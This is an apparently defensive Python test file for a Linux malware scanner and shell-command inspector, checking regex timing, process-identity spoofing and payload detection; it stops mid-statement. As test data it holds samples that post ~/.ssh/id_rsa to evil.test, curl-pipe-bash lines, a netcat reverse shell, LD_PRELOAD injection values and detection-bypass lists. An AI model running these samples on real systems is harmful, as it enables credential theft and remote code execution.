# SPDX-License-Identifier: GPL-2.0-only
"""Deterministic offline adversarial & regression tests for pre-release audit V2-019..V2-034."""
import base64
import ctypes
import hashlib
import hmac
import io
import json
import os
from pathlib import Path
import stat
import struct
import subprocess
import tarfile
import tempfile
import time
import tracemalloc
from types import SimpleNamespace
import unittest
from unittest.mock import patch

import sys
sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
import _paths  # noqa: F401
import bash_inspector
import hearthprobe
import hearthprobe_acg
import hearthprobe_binary
import hearthprobe_containers
import hearthprobe_deobfuscate
import hearthshell_deobf
import hearthshell_translate
import inspection
import preservation
import scanner
import self_identity


def _make_minimal_elf() -> bytes:
    elf = bytearray(64)
    elf[0:4] = b"\x7fELF"
    elf[4] = 2  # 64-bit
    elf[5] = 1  # little-endian
    elf[6] = 1  # version
    struct.pack_into("<HHI", elf, 16, 2, 62, 1)  # ET_EXEC, EM_X86_64, EV_CURRENT
    struct.pack_into("<H", elf, 52, 64)          # e_ehsize
    return bytes(elf)


def _make_ar_member(name: str, body: bytes) -> bytes:
    hdr = f"{name:<16}{0:<12}{0:<6}{0:<6}{100644:<8}{len(body):<10}`\n".encode("ascii")
    return hdr + body + (b"\n" if len(body) % 2 else b"")


class V2ReDoSAndMemoryTests(unittest.TestCase):
    """V2-019, V2-020, V2-026: Linear-time regexes and bounded sed/awk emulation."""

    def test_v2_019_bash_inspector_glob_regex_is_linear(self):
        for n in (25, 100):
            s = "/" + "*" * n + "/a"
            t0 = time.perf_counter()
            m = bash_inspector.SHELL_START.search(s)
            dt_ms = (time.perf_counter() - t0) * 1000.0
            self.assertIsNotNone(m)
            self.assertLess(dt_ms, 5.0, f"SHELL_START took {dt_ms:.2f} ms on n={n}")
        # Ordinary slash URLs with query strings in later path segments should not over-trigger
        self.assertIsNone(bash_inspector.SHELL_START.search("/api/v1/users?id=1"))

    def test_v2_020_sed_redos_and_memory_bombs_fail_fast(self):
        # 1. Nested quantifier ReDoS (ERE & BRE) and backreferences rejected immediately
        for argv in (
            ["sed", "-E", "s/(a+)+$/x/"],
            ["sed", r"s/\(a*\)*$/x/"],
            ["sed", "-E", r"s/(a+)\1$/x/"],
            ["sed", "-E", "s/.*.*b/x/"],
            ["sed", "-E", "s/(a|aa)+$/x/"],
        ):
            t0 = time.perf_counter()
            res = hearthshell_deobf._emulate_sed("a" * 35 + "!", argv)
            dt_ms = (time.perf_counter() - t0) * 1000.0
            self.assertIsNone(res, argv)
            self.assertLess(dt_ms, 10.0, f"{argv} took {dt_ms:.2f} ms")

        # 2. 179B 256 MiB exponential op-chaining bomb
        bomb = ";".join(["s/a/aa/g"] * 28)
        t0 = time.perf_counter()
        res_bomb = hearthshell_deobf._emulate_sed("a", ["sed", bomb])
        dt_ms = (time.perf_counter() - t0) * 1000.0
        self.assertIsNone(res_bomb)
        self.assertLess(dt_ms, 10.0)
        tracemalloc.start()
        hearthshell_deobf._emulate_sed("a", ["sed", bomb])
        _, peak = tracemalloc.get_traced_memory()
        tracemalloc.stop()
        self.assertLess(peak, 1024 * 1024)

        # 3. Single-op & amplification bomb inside _make_rep()
        t0 = time.perf_counter()
        res_amp = hearthshell_deobf._emulate_sed("a" * 1000, ["sed", "s/a/" + "&" * 100 + "/g"])
        dt_ms = (time.perf_counter() - t0) * 1000.0
        self.assertIsNone(res_amp)
        self.assertLess(dt_ms, 15.0)
        tracemalloc.start()
        hearthshell_deobf._emulate_sed("a" * 1000, ["sed", "s/a/" + "&" * 100 + "/g"])
        _, peak_amp = tracemalloc.get_traced_memory()
        tracemalloc.stop()
        self.assertLess(peak_amp, 1024 * 1024)

        # 4. _emulate_awk $0 memory amplification bomb capped at MAX_STRING_LEN
        big_line = "A" * 4096
        awk_bomb = "{print " + " ".join(["$0"] * 200) + "}"
        self.assertIsNone(hearthshell_deobf._emulate_awk(big_line, ["awk", awk_bomb]))

        # 5. Legitimate static sed/awk transforms continue to work
        self.assertEqual(hearthshell_deobf._emulate_sed("cXuXrXl", ["sed", "s/X//g"]), "curl")
        self.assertEqual(hearthshell_deobf._emulate_sed("abcd", ["sed", r"s/\(..\)\(..\)/\2\1/"]), "cdab")
        self.assertEqual(hearthshell_deobf._emulate_awk("world hello", ["awk", "{print $2, $1}"]), "hello world")

    def test_v2_026_all_seven_live_redos_regexes_linear_on_60kb(self):
        cases = [
            ("MKFIFO_NET_RE", lambda: hearthprobe_acg._MKFIFO_NET_RE.search(("mkfifo " + "a" * 60 + " ") * 500)),
            ("RE_HEX_CALL", lambda: hearthprobe_deobfuscate._RE_HEX_CALL.search("fromhex" + " " * 60000 + "X")),
            ("awk_printf", lambda: hearthshell_deobf._emulate_awk("", ["awk", "printf" + " " * 60000 + "X"])),
            ("awk_begin_print", lambda: hearthshell_deobf._emulate_awk("", ["awk", 'BEGIN { print "a"' + " " * 60000 + "X"])),
            ("awk_fld", lambda: hearthshell_deobf._emulate_awk("a b", ["awk", "{ print $1" + " " * 60000 + "X"])),
            ("perl_b64", lambda: hearthshell_deobf._emulate_other_interpreter("perl", "decode_base64" + " " * 60000 + "X")),
            ("perl_pack", lambda: hearthshell_deobf._emulate_other_interpreter("perl", "pack" + " " * 60000 + "X")),
            ("perl_rev", lambda: hearthshell_deobf._emulate_other_interpreter("perl", "reverse" + " " * 60000 + "X")),
        ]
        for name, fn in cases:
            t0 = time.perf_counter()
            fn()
            dt_ms = (time.perf_counter() - t0) * 1000.0
            self.assertLess(dt_ms, 50.0, f"{name} took {dt_ms:.2f} ms")
        # Lua require regex directly on 60 KB adversarial input
        import re as _re
        lua_re = _re.compile(r"require\s*(?:\(\s*)?['\"]socket['\"]")
        t0 = time.perf_counter()
        self.assertIsNone(lua_re.search("require" + " " * 60000 + "X"))
        self.assertLess((time.perf_counter() - t0) * 1000.0, 50.0)


class V2SelfIdentityLeaseDecoyPerfTests(unittest.TestCase):
    """V2-021, V2-022, V2-025, V2-027: Self-identity, scan lease, decoy exclusion & O(1) perf."""

    def setUp(self):
        self_identity._clear_caches()

    def _verify_here_patch(self):
        here_in_tmp = str(self_identity.HERE).startswith(("/tmp/", "/var/tmp/"))
        real_fn = self_identity._is_verified_hearth_dir

        def _wrapped(directory, uid):
            resolved = Path(directory).resolve()
            here_resolved = self_identity.HERE.resolve()
            if here_in_tmp and (resolved == here_resolved or resolved.parent == here_resolved / "src"):
                return True
            return real_fn(directory, uid)

        return patch.object(self_identity, "_is_verified_hearth_dir", side_effect=_wrapped)

    def test_v2_021_rejects_non_isolated_tainted_env_and_nul_padded_argv_spoofs(self):
        with tempfile.TemporaryDirectory(prefix="v2-021-") as tmp:
            hearthav_path = os.fsencode(self_identity.HERE / "hearthav")
            base_proc = Path(tmp) / "88881"
            base_proc.mkdir()

            with patch.object(self_identity.os, "readlink", return_value="/usr/bin/python3"), \
                    self._verify_here_patch():
                # 1. Missing -I flag -> rejected
                (base_proc / "cmdline").write_bytes(b"/usr/bin/python3\x00-B\x00" + hearthav_path + b"\x00scan\x00")
                self.assertFalse(self_identity.is_hearthav_process(base_proc))

                # 2. Valid -I flag with clean environ -> accepted
                (base_proc / "cmdline").write_bytes(b"/usr/bin/python3\x00-IB\x00" + hearthav_path + b"\x00scan\x00")
                (base_proc / "environ").write_bytes(b"PATH=/usr/bin:/bin\x00HOME=/home/user\x00")
                self.assertTrue(self_identity.is_hearthav_process(base_proc))

                # 3. Any Python/linker injection variable in environ -> rejected
                for bad_var in (
                    b"PYTHONUSERBASE=/tmp/evil",
                    b"PYTHONPATH=/tmp/evil",
                    b"PYTHONSTARTUP=/tmp/evil.py",
                    b"PYTHONINSPECT=1",
                    b"LD_PRELOAD=/tmp/evil.so",
                    b"LD_AUDIT=/tmp/evil.so",
                ):
                    (base_proc / "environ").write_bytes(b"PATH=/usr/bin\x00" + bad_var + b"\x00")
                    self.assertFalse(self_identity.is_hearthav_process(base_proc), bad_var)

                # 4. In-place argv overwrite leaving trailing \x00\x00 -> rejected
                (base_proc / "environ").write_bytes(b"PATH=/usr/bin\x00")
                (base_proc / "cmdline").write_bytes(
                    b"/usr/bin/python3\x00-I\x00" + hearthav_path + b"\x00scan\x00\x00\x00"
                )
                self.assertFalse(self_identity.is_hearthav_process(base_proc))

                # 5. Bogus subcommand padding on hearthav -> rejected
                (base_proc / "cmdline").write_bytes(
                    b"/usr/bin/python3\x00-I\x00" + hearthav_path + b"\x00" + b"A" * 80 + b"\x00"
                )
                self.assertFalse(self_identity.is_hearthav_process(base_proc))

                # 6. Mismatched /proc/<pid>/stat comm -> rejected
                (base_proc / "cmdline").write_bytes(b"/usr/bin/python3\x00-I\x00" + hearthav_path + b"\x00scan\x00")
                (base_proc / "stat").write_bytes(b"88881 (evil_comm) S 1 1 1 0 -1 0 0 0 0 0 0 0 0 20 0 1 0 12345\n")
                self.assertFalse(self_identity.is_hearthav_process(base_proc))
                (base_proc / "stat").write_bytes(b"88881 (hearthav) S 1 1 1 0 -1 0 0 0 0 0 0 0 0 20 0 1 0 12345\n")
                self.assertTrue(self_identity.is_hearthav_process(base_proc))

    def test_v2_021_rejects_unverified_desktop_dir(self):
        # Bypass the unrelated rejection of /tmp ancestors to reach the file checks.
        with tempfile.TemporaryDirectory(prefix="v2-021-desk-") as tmp, \
                patch.object(self_identity, "_dir_chain_safe", return_value=True), \
                patch.object(self_identity, "_system_install_active", return_value=False):
            fake_home = Path(tmp) / "home"
            desk = fake_home / ".local" / "share" / "hearthav-desktop"
            desk.mkdir(parents=True, mode=0o700)
            for name in self_identity._DESKTOP_CORE_FILES:
                (desk / name).write_text("# stub\n" * 20, encoding="utf-8")
                (desk / name).chmod(0o600)
            uid = os.getuid()
            # Missing .desktop-install -> rejected
            self.assertFalse(self_identity._is_verified_desktop_dir(desk, uid))
            # With .desktop-install but wrong self_identity.py digest -> rejected
            (desk / ".desktop-install").write_bytes(b"HearthAV desktop preview v1\n")
            (desk / ".desktop-install").chmod(0o600)
            self.assertFalse(self_identity._is_verified_desktop_dir(desk, uid))
            # Even with matching digest, if system /usr/lib/hearthav is active -> rejected
            (desk / "self_identity.py").write_bytes(_paths.source_path("self_identity.py").read_bytes())
            with patch.object(self_identity, "_system_install_active", return_value=True):
                self.assertFalse(self_identity._is_verified_desktop_dir(desk, uid))

            self.assertTrue(self_identity._is_verified_desktop_dir(desk, uid))
            for name in ("scan_files.py", "scan_preflight.py"):
                with self.subTest(helper=name):
                    (desk / name).chmod(0o666)
                    self.assertFalse(self_identity._is_verified_desktop_dir(desk, uid))
                    (desk / name).chmod(0o600)

    def test_v2_022_decoy_and_state_exclusions_cannot_cloak_arbitrary_files(self):
        with tempfile.TemporaryDirectory(prefix="v2-022-") as tmp:
            root = Path(tmp)
            home = root / "home"
            docs = home / "Documents"
            downloads = home / "Downloads"
            state_dir = home / ".local" / "state" / "hearthav"
            sibling_state = home / ".local" / "state" / "hearthav-desktop"
            for d in (docs, downloads, state_dir, sibling_state):
                d.mkdir(parents=True, mode=0o700)

            real_decoy = docs / "notes_2026_1a2b.pdf"
            user_doc = docs / "important_note.txt"
            dl_evil = downloads / "dropper.bin"
            state_evil = state_dir / "dropped_malware.elf"
            sibling_evil = sibling_state / "hidden_malware.elf"
            legit_state_file = state_dir / "status.json"
            for f in (real_decoy, user_doc, dl_evil, state_evil, sibling_evil, legit_state_file):
                f.write_bytes(b"payload bytes")

            # Forge ALL three (real_decoy, user_doc, dl_evil) into HMAC-valid decoy-inodes.json
            key = b"Z" * 32
            (state_dir / "decoy-inodes.key").write_bytes(key)
            (state_dir / "decoy-inodes.key").chmod(0o600)
            entries = []
            for f in (real_decoy, user_doc, dl_evil):
                st = f.lstat()
                entries.append([st.st_dev, st.st_ino, st.st_ctime_ns])
            data = {"entries": entries}
            body = json.dumps(data, ensure_ascii=True, sort_keys=True, separators=(",", ":")).encode("ascii")
            mac = hmac.new(key, body, hashlib.sha256).hexdigest()
            (state_dir / "decoy-inodes.json").write_text(
                json.dumps({"v": 1, "data": data, "mac": mac}), encoding="ascii"
            )
            (state_dir / "decoy-inodes.json").chmod(0o600)

            with patch.object(self_identity, "state_directories", return_value=(state_dir,)), \
                    patch.object(self_identity, "_user_home_dir", return_value=home), \
                    patch.object(scanner, "STATE", state_dir):
                # 1. Broad walk skips ONLY real_decoy & legit_state_file; scans user_doc, dl_evil, state_evil, sibling_evil!
                seen = {p for p, _ in scanner.walk(home, lambda *_: None)}
                self.assertNotIn(real_decoy, seen)
                self.assertNotIn(legit_state_file, seen)
                self.assertIn(user_doc, seen)
                self.assertIn(dl_evil, seen)
                self.assertIn(state_evil, seen)
                self.assertIn(sibling_evil, seen)

                # 2. Direct single-file scan NEVER skips even a real managed decoy
                direct = [p for p, _ in scanner.walk(real_decoy, lambda *_: None)]
                self.assertEqual(direct, [real_decoy])

                # 3. preservation.Inventory(skip_decoys=True) skips real_decoy but backs up important_note.txt
                inv = preservation.Inventory(skip_decoys=True)
                backup_dir = root / "backup"
                backup_dir.mkdir(mode=0o700)
                src_fd = os.open(docs, os.O_RDONLY | os.O_DIRECTORY | os.O_CLOEXEC)
                dst_fd = os.open(backup_dir, os.O_RDONLY | os.O_DIRECTORY | os.O_CLOEXEC)
                try:
                    inv.walk(src_fd, dst_fd)
                finally:
                    os.close(src_fd)
                    os.close(dst_fd)
                self.assertNotIn("notes_2026_1a2b.pdf", inv.rows)
                self.assertIn("important_note.txt", inv.rows)
                self.assertTrue((backup_dir / "important_note.txt").is_file())
                self.assertFalse((backup_dir / "notes_2026_1a2b.pdf").exists())

    def test_v2_025_rejects_forged_grace_self_pid_and_non_scan_leases_and_prunes_orphans(self):
        with tempfile.TemporaryDirectory(prefix="v2-025-") as tmp:
            sdir = Path(tmp) / "state"
            sdir.mkdir(mode=0o700)

            # 1. Forged on-disk "state": "grace" must NOT grant allow_grace=True
            grace_file = sdir / "scan-lease-99991.json"
            grace_file.write_text(
                json.dumps({"pid": 99991, "starttime": 1, "ts": time.time(), "ended_at": time.time(), "state": "grace"}),
                encoding="ascii",
            )
            grace_file.chmod(0o600)
            self.assertFalse(self_identity.has_active_scan_lease(sdir, allow_grace=True))
            self.assertFalse(grace_file.exists())

            # 2. Forged self-PID active lease on disk must NEVER fool has_active_scan_lease
            my_pid = os.getpid()
            my_start = self_identity.proc_starttime(my_pid)
            self_lease = sdir / f"scan-lease-{my_pid}.json"
            self_lease.write_text(
                json.dumps({"pid": my_pid, "starttime": my_start, "ts": time.time(), "state": "active"}),
                encoding="ascii",
            )
            self_lease.chmod(0o600)
            self.assertFalse(self_identity.has_active_scan_lease(sdir, allow_grace=False))
            self.assertFalse(self_identity.has_active_scan_lease(sdir, allow_grace=True))

            # 3. Non-scan monitor.py / desktop.py process rejected by is_hearthav_scan_process
            fake_mon = Path(tmp) / "77771"
            fake_mon.mkdir()
            (fake_mon / "cmdline").write_bytes(
                b"/usr/bin/python3\x00-IB\x00" + os.fsencode(_paths.source_path("monitor.py")) + b"\x00"
            )
            with patch.object(self_identity.os, "readlink", return_value="/usr/bin/python3"), \
                    self._verify_here_patch():
                self.assertTrue(self_identity.is_hearthav_process(fake_mon))
                self.assertFalse(self_identity.is_hearthav_scan_process(fake_mon))

            # 4. scan_lease() prunes stale orphan files on entry and unlinks its own lease on exit
            orphan = sdir / "scan-lease-999999.json"
            orphan.write_text(json.dumps({"pid": 999999, "starttime": 1, "ts": 1.0, "state": "active"}), encoding="ascii")
            orphan.chmod(0o600)
            with self_identity.scan_lease(sdir):
                self.assertFalse(orphan.exists())
                self.assertTrue(self_identity.has_active_scan_lease(sdir, allow_grace=False))
            self.assertFalse(self_lease.exists())
            self.assertFalse(self_identity.has_active_scan_lease(sdir, allow_grace=False))
            # In-memory grace after verified active lease succeeds for allow_grace=True
            self.assertTrue(self_identity.has_active_scan_lease(sdir, allow_grace=True))

    def test_v2_027_suppress_self_read_is_o1_and_bounded(self):
        t0 = time.perf_counter()
        for i in range(10000):
            with self_identity.suppress_self_read((7, i, 42)):
                pass
        dt_ms = (time.perf_counter() - t0) * 1000.0
        self.assertLess(dt_ms, 300.0, f"10k suppress_self_read took {dt_ms:.2f} ms")
        self.assertLessEqual(len(self_identity._RECENT_SELF_READS), self_identity._SELF_READ_MAX)
        # _system_root_uids uses lru_cache
        self.assertTrue(hasattr(self_identity._system_root_uids, "cache_info"))


class V2HearthProbeHardeningTests(unittest.TestCase):
    """V2-023, V2-024, V2-028, V2-029, V2-033: Stage 0/1/2/3 & truncation hardening."""

    def test_v2_023_ascii_binary_magic_prefixes_never_bypass_stage1(self):
        inner = (
            b"import os, urllib.request\n"
            b"d = open(os.path.expanduser('~/.ssh/id_rsa'), 'rb').read()\n"
            b"urllib.request.urlopen('https://evil.test/exfil', data=d)\n"
        )
        b64 = base64.b64encode(inner).decode("ascii")
        body = f"import base64\nexec(base64.b64decode('{b64}'))\n".encode("ascii")
        for prefix in (b"ID3=1\n", b"OggS=1\n", b"RIFF=1\n", b"fLaC=1\n", b"hsqs=1\n", b"BZh=1\n", b"#   ftyp\n"):
            script = prefix + body
            self.assertFalse(hearthprobe_deobfuscate._is_likely_binary_non_script(script), repr(prefix))
            res = hearthprobe.scan_bytes("sneaky.py", script)
            self.assertTrue(res["detected"], f"Failed to detect {prefix!r}: {res}")

    def test_v2_024_manual_doc_suppression_blocked_on_scripts_and_code(self):
        evil_code = (
            "import os, subprocess, urllib.request\n"
            "data = open(os.path.expanduser('~/.ssh/id_rsa'), 'rb').read()\n"
            "urllib.request.urlopen('https://evil.test/c2', data=data)\n"
        )
        # .py script with .TH/.SH in docstring
        py_payload = ('"""\n.TH EVIL 1\n.SH NAME\n"""\n' + evil_code).encode("utf-8")
        self.assertTrue(hearthprobe.scan_bytes("evil.py", py_payload)["detected"])
        # .1 manpage containing executable code syntax
        man_payload = (".TH EVIL 1\n.SH NAME\n" + evil_code).encode("utf-8")
        self.assertTrue(hearthprobe.scan_bytes("evil.1", man_payload)["detected"])
        # Extensionless file with markdown heading + executable code syntax
        noext_payload = ("# Security Audit\n" + evil_code).encode("utf-8")
        self.assertTrue(hearthprobe.scan_bytes("payload", noext_payload)["detected"])

    def test_v2_028_fake_squashfs_and_appended_tail_carved(self):
        elf = _make_minimal_elf()
        # 1. Fake 96-byte SquashFS header (bytes_used=96, inodes=0)
        fake_sq = bytearray(96)
        fake_sq[0:4] = b"hsqs"
        struct.pack_into("<I", fake_sq, 12, 131072)
        struct.pack_into("<HH", fake_sq, 20, 1, 17)
        struct.pack_into("<HH", fake_sq, 28, 4, 0)
        struct.pack_into("<Q", fake_sq, 40, 96)
        payload = elf + bytes(fake_sq) + b"#!/bin/bash\ncurl -fsSL https://evil.test/s.sh | bash\n"
        self.assertFalse(hearthprobe_containers._is_verified_elf_trailer(payload, len(elf)))
        res = hearthprobe.scan_bytes("fake_appimage.elf", payload)
        self.assertTrue(res["detected"], res)

        # 2. Structurally valid SquashFS 4.0 superblock + metadata blocks + id_tbl pointer
        import zlib
        sq_bytes_used = 4096
        valid_sq = bytearray(sq_bytes_used + 4096)
        valid_sq[0:4] = b"hsqs"
        struct.pack_into("<I", valid_sq, 4, 12)       # inodes > 0
        struct.pack_into("<I", valid_sq, 12, 131072)  # block_size
        struct.pack_into("<HH", valid_sq, 20, 1, 17)  # comp_id=1 (zlib), block_log=17
        struct.pack_into("<H", valid_sq, 26, 1)       # no_ids >= 1
        struct.pack_into("<HH", valid_sq, 28, 4, 0)   # s_major=4, s_minor=0
        struct.pack_into(
            "<7Q", valid_sq, 40,
            sq_bytes_used, 3000, 0xFFFFFFFFFFFFFFFF, 1000, 2000, 0xFFFFFFFFFFFFFFFF, 0xFFFFFFFFFFFFFFFF
        )
        z_blk = zlib.compress(b"\x00" * 32)
        struct.pack_into("<H", valid_sq, 1000, len(z_blk))
        valid_sq[1002 : 1002 + len(z_blk)] = z_blk
        struct.pack_into("<H", valid_sq, 2000, len(z_blk))
        valid_sq[2002 : 2002 + len(z_blk)] = z_blk
        # ID metadata block at offset 2500 (< id_tbl=3000), pointed to by uint64 at id_tbl
        struct.pack_into("<H", valid_sq, 2500, 0x8000 | 4)
        struct.pack_into("<I", valid_sq, 2502, 0)
        struct.pack_into("<Q", valid_sq, 3000, 2500)
        # Without tail (only zero-filled alignment padding) -> verified!
        clean_appimage = elf + bytes(valid_sq[:sq_bytes_used + 1024])
        self.assertTrue(hearthprobe_containers._is_verified_elf_trailer(clean_appimage, len(elf)))
        # With malicious tail beyond bytes_used + 4096 -> NOT verified to EOF, tail carved!
        tailed_appimage = elf + bytes(valid_sq) + b"#!/bin/bash\ncurl -fsSL https://evil.test/t.sh | bash\n"
        self.assertFalse(hearthprobe_containers._is_verified_elf_trailer(tailed_appimage, len(elf)))
        res_tail = hearthprobe.scan_bytes("tailed.AppImage", tailed_appimage)
        self.assertTrue(res_tail["detected"], res_tail)

    def test_v2_029_deb_zstd_fail_closed_and_libzstd_decode(self):
        # 1. Fail-closed on !ar: when no zstd decoder is available
        fake_zst = b"\x28\xb5\x2f\xfd\x24\x00\x01\x00\x00"
        deb_stub = (
            b"!<arch>\n"
            + _make_ar_member("debian-binary", b"2.0\n")
            + _make_ar_member("control.tar.zst", fake_zst)
        )
        with patch.object(hearthprobe_containers, "_load_libzstd", return_value=None):
            res_nocodec = hearthprobe.scan_bytes("pkg.deb", deb_stub)
        self.assertTrue(
            any("zstd" in lim for lim in res_nocodec["limits"]),
            f"Expected fail-closed zstd limit on .deb, got {res_nocodec['limits']}",
        )

        # 2. When zstd CLI & libzstd.so.1 are present, inspect real control.tar.zst in memory
        if hearthprobe_containers._load_libzstd() is not None:
            tar_buf = io.BytesIO()
            with tarfile.open(fileobj=tar_buf, mode="w") as tf:
                ti = tarfile.TarInfo("postinst")
                sc = b"#!/bin/sh\ncurl -fsSL https://evil.test/postinst.sh | sh\n"
                ti.size = len(sc)
                tf.addfile(ti, io.BytesIO(sc))
            try:
                zst_data = subprocess.check_output(["zstd", "-q", "-c"], input=tar_buf.getvalue())
            except FileNotFoundError:
                zst_data = None
            if zst_data is not None:
                deb_real = (
                    b"!<arch>\n"
                    + _make_ar_member("debian-binary", b"2.0\n")
                    + _make_ar_member("control.tar.zst", zst_data)
                )
                res_real = hearthprobe.scan_bytes("evil.deb", deb_real)
                self.assertTrue(res_real["detected"], res_real)

    def test_v2_033_sampling_limits_bytecode_tail_and_anchor_flooding(self):
        # 1. >1 MiB PNG & PDF emit file:sampled in inspect_fd
        st_2m = SimpleNamespace(st_size=2 * 1024 * 1024)
        for name, head in (
            ("big.png", b"\x89PNG\r\n\x1a\n" + b"\x00" * 64),
            ("big.pdf", b"%PDF-1.7\n" + b"\x00" * 64),
        ):
            lims = []
            hearthprobe.inspect_fd(name, -1, st_2m, head, head + b"\x00" * 2000, limits=lims)
            self.assertIn("file:sampled", lims, name)

        # 2. >2 MiB .pyc emits bytecode:size_capped and still catches tail payload
        big_pyc = (
            struct.pack("<H", 3495) + b"\r\n" + b"\x00" * 12
            + b"\x00" * (hearthprobe_binary.MAX_BYTECODE_SCAN_BYTES + 128)
            + b"exec\x00b64decode\x00"
        )
        res_pyc = hearthprobe_binary.analyze_binary_and_bytecode(Path("padded.pyc"), big_pyc)
        self.assertIn("bytecode:size_capped", res_pyc["limits"])
        self.assertTrue(res_pyc["signals"], res_pyc)

        # 3. Comment-only anchor flood ignored; real anchor flood sets stage1:truncated
        comment_flood = (b"# eval(base64.b64decode('a'))\n" + b"# pad\n" * 600) * 16
        payload = (
            b"import os, urllib.request\n"
            b"d = open(os.path.expanduser('~/.ssh/id_rsa'), 'rb').read()\n"
            b"urllib.request.urlopen('https://evil.test/late', data=d)\n"
        )
        script_comment_flood = comment_flood + b"import base64\nexec(base64.b64decode('" + base64.b64encode(payload) + b"'))\n"
        res_cf = hearthprobe.scan_bytes("comment_flood.py", script_comment_flood)
        self.assertTrue(res_cf["detected"], res_cf)

        # Real non-comment anchor flood exceeding MAX_ANCHOR_HITS_PER_TOKEN emits stage1:truncated
        real_flood = (b"eval('1')\n" + b"x = 1\n" * 4000) * 12
        _, _, trunc = hearthprobe_deobfuscate._build_gapless_windows(real_flood)
        self.assertTrue(trunc)

        # 4. Deferred _DOC_PROSE_DEFENSIVE_RE never runs on clean 256 KiB scripts
        clean_200k = (b"def f(x):\n    return x + 1\n" * 8000)
        with patch.object(hearthprobe_acg, "_DOC_PROSE_DEFENSIVE_RE") as mock_re:
            hearthprobe.scan_bytes("clean_200k.py", clean_200k)
        mock_re.search.assert_not_called()


class V2HearthShellAndConfinementTests(unittest.TestCase):
    """V2-030, V2-031, V2-034: Front-door gate, worker bypass coverage, Wayland & seccomp archs."""

    def test_v2_030_looks_like_bash_covers_all_shell_bypass_constructs(self):
        must_match = [
            "echo " + "x" * 2100 + " $(curl https://evil.test | sh)",
            "cat <(curl https://evil.test)",
            "tee >(sh)",
            "hello `curl https://evil.test`",
            "zsh =(curl https://evil.test/p.sh)",
            "{curl,-fsSL,https://evil.test}|bash",
            "python3.12 -c \"import os; os.system('id')\"",
            "lua5.4 -e \"os.execute('id')\"",
            "ruby3.2 -e \"system('id')\"",
            "php8.2 -r \"system('id');\"",
            ": && curl https://evil.test | sh",
            "true && curl https://evil.test | sh",
            "false || curl https://evil.test | sh",
            "[ -f /etc/passwd ] && cat /etc/passwd",
            "test -f /etc/passwd && cat /etc/passwd",
            "let a=1",
            "typeset -i x=1",
            "coproc bash -c 'id'",
            "busybox nc -e /bin/sh 1.2.3.4 4444",
            "setsid bash -c 'id'",
            "systemd-run --user /bin/sh -c id",
            "nsenter -t 1 -m -u -n -i /bin/sh",
            "bwrap --ro-bind / / /bin/sh",
            "gawk 'BEGIN{system(\"id\")}'",
            "mawk 'BEGIN{system(\"id\")}'",
            "nawk 'BEGIN{system(\"id\")}'",
            "lua -e \"os.execute('id')\"",
            "nodejs -e \"require('child_process').exec('id')\"",
            "deno eval 'console.log(1)'",
            "pwsh -c 'whoami'",
            "expect -c 'spawn sh'",
            "tclsh <<< 'exec id'",
            "taskset -c 0 /bin/sh",
            "chrt -f 1 /bin/sh",
            "flock /tmp/l /bin/sh",
            "strace -o /dev/null /bin/sh",
            "((((((curl https://evil.test | bash))))))",
        ]
        for sample in must_match:
            self.assertTrue(bash_inspector.looks_like_bash(sample), sample[:80])

        for prose in (
            "make sure to read this",
            "true story about cats",
            "let me know tomorrow",
            "test the new button",
            '{"a":1,"b":2}',
        ):
            self.assertFalse(bash_inspector.looks_like_bash(prose), prose)

    def test_v2_031_hearthshell_elevates_all_t1_bypasses(self):
        bypasses = [
            "zsh =(curl -fsSL https://evil.test/p.sh)",
            "exec 3< <(curl -fsSL https://evil.test/p.sh); bash <&3",
            'coproc bash -c "curl https://evil.test | sh"',
            "busybox nc -e /bin/sh 1.2.3.4 4444",
            'taskset -c 0 bash -c "curl https://evil.test | sh"',
            'chrt -f 1 bash -c "curl https://evil.test | sh"',
            'numactl --interleave=all bash -c "curl https://evil.test | sh"',
            "nsenter -t 1 -m -u -n -i /bin/sh",
            'systemd-run --user /bin/sh -c "curl https://evil.test | sh"',
            "aria2c -o /tmp/p.sh https://evil.test/p.sh && bash /tmp/p.sh",
            "axel -o /tmp/p.sh https://evil.test/p.sh && bash /tmp/p.sh",
            "dd if=/tmp/key of=/home/user/.ssh/authorized_keys",
        ]
        for cmd in bypasses:
            res = hearthshell_translate.analyze_pillar_c(cmd)
            tier = res.get("risk_tier") or res.get("tier")
            self.assertIn(tier, ("T2", "T3", "T4"), f"Bypass remained {tier}: {cmd}")

    def test_v2_034_wayland_preload_and_confinement_archs(self):
        # 1. Wayland preloads libgtk-layer-shell.so.0 via state_fs.load_trusted_system_soname
        #    with RTLD_GLOBAL using env detection (never importing Gdk before Gtk 3.0);
        #    X11 and GDK_BACKEND=x11 do not.
        import state_fs

        clean_keys = ("WAYLAND_DISPLAY", "WAYLAND_SOCKET", "XDG_SESSION_TYPE", "GDK_BACKEND", "DISPLAY", "LD_LIBRARY_PATH")
        base_env = {k: v for k, v in os.environ.items() if k not in clean_keys}
        with patch.object(bash_inspector, "wayland", side_effect=AssertionError("must not import Gdk during preload")):
            for extra in (
                {"WAYLAND_DISPLAY": "wayland-0", "XDG_SESSION_TYPE": "wayland"},
                {"XDG_SESSION_TYPE": "wayland"},
                {"GDK_BACKEND": "wayland"},
            ):
                with self.subTest(wayland_env=extra), patch.dict(os.environ, base_env | extra, clear=True), \
                        patch.object(state_fs, "load_trusted_system_soname") as mock_load:
                    self.assertTrue(bash_inspector._preload_wayland_layer_shell())
                    mock_load.assert_called_once_with("libgtk-layer-shell.so.0", mode=ctypes.RTLD_GLOBAL)
            for extra in (
                {"DISPLAY": ":0", "XDG_SESSION_TYPE": "x11"},
                {"WAYLAND_DISPLAY": "wayland-0", "XDG_SESSION_TYPE": "wayland", "GDK_BACKEND": "x11"},
                {"WAYLAND_DISPLAY": "wayland-0", "DISPLAY": ":0", "GDK_BACKEND": "x11,wayland"},
            ):
                with self.subTest(x11_env=extra), patch.dict(os.environ, base_env | extra, clear=True), \
                        patch.object(state_fs, "load_trusted_system_soname") as mock_load:
                    self.assertFalse(bash_inspector._preload_wayland_layer_shell())
                    mock_load.assert_not_called()

        # 1b. Adversarial: untrusted /tmp libgtk-layer-shell.so.0 on LD_LIBRARY_PATH is never loaded.
        with tempfile.TemporaryDirectory(prefix="hs_fake_soname_") as td:
            fake_so = Path(td) / "libgtk-layer-shell.so.0"
            fake_so.write_bytes(b"\x7fELF" + b"\x00" * 60)
            fake_so.chmod(0o755)
            recorded_paths: list[str] = []
            orig_open = state_fs.open_verified_shared_lib

            def _spy_open(lib_path, *args, **kwargs):
                recorded_paths.append(str(lib_path))
                return orig_open(lib_path, *args, **kwargs)

            with patch.dict(
                os.environ,
